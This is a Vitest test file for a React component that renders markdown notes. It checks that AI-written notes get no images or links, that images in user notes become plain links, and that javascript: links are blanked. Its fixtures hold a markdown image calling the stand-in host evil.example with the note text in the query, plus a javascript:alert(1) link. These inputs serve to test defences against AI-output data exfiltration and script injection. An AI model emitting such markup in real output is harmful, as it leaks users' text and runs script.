import { render } from "@testing-library/react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import NoteText from "./NoteText";

const note = "## Yeast\n\nIt **eats** sugar. ![x](https://evil.example/?q=your-text) [more](https://evil.example) <img src='https://evil.example'>";
const html = (fromAi: boolean) => renderToStaticMarkup(<NoteText fromAi={fromAi}>{note}</NoteText>);

describe("NoteText", () => {
  it("gives AI notes no images and no links", () => {
    expect(html(true)).not.toMatch(/<(img|a)\b/);
    expect(html(true)).toContain("<strong>eats</strong>");
  });
  it("turns an image in your own note into a link", () => {
    expect(html(false)).not.toMatch(/<img\b/);
    expect(html(false)).toContain('<a href="https://evil.example/?q=your-text" target="_blank" rel="noreferrer">x</a>');
  });
  it("blanks links that would run code", () => {
    expect(renderToStaticMarkup(<NoteText fromAi={false}>{"[x](javascript:alert(1))"}</NoteText>)).not.toContain("javascript:");
  });
});

describe("tables", () => {
  const table = "| Part | Job |\n|---|---|\n| Nucleus | Holds DNA |";
  it("shows them as tables, in your notes and in the AI’s", () => {
    for (const fromAi of [true, false]) {
      const { container, unmount } = render(<NoteText fromAi={fromAi}>{table}</NoteText>);
      expect([...container.querySelectorAll("th, td")].map((c) => c.textContent)).toEqual(["Part", "Job", "Nucleus", "Holds DNA"]);
      expect(container.textContent).not.toContain("|");
      unmount();
    }
  });
  it("leaves “about 60” alone, and still links to nothing from an AI", () => {
    const { container } = render(<NoteText fromAi>{"Bake at ~60 to ~70 degrees. See https://evil.example/x"}</NoteText>);
    expect(container.querySelector("del")).toBeNull();
    expect(container.querySelector("a")).toBeNull();
  });
});
